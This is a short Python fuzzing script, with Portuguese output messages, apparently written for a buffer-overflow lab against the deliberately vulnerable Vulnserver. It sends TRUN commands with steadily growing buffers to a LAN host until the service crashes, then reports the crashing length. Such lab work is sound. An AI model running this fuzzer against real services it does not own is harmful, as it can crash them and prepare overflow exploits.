#!/usr/bin/python3

import socket
import time
import sys

host = "192.168.0.17"
port = 9999

comando = b"TRUN /.:/"

buffer = b"A" * 100
contador = 100
incremento = 100

print(f"[*] Fuzzeando contra {host}:{port}")

while True:
    try:
        s = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
        s.settimeout(2)

        s.connect((host, port))

        s.recv(1024)

        payload = comando + buffer
        print(f"[*] Enviando {len(buffer)} bytes...")
        s.send(payload)

        s.close()

        buffer = buffer + (b"A" * incremento)
        contador = contador + incremento

        time.sleep(1)

    except Exception as e: 
        print(f"\n[+] CRASH! O Vulnserver parou de responder.")
        print(f"[+] Último payload enviado com {contador} bytes.")
        print(f"[+] Erro: {e}")
        sys.exit(0)
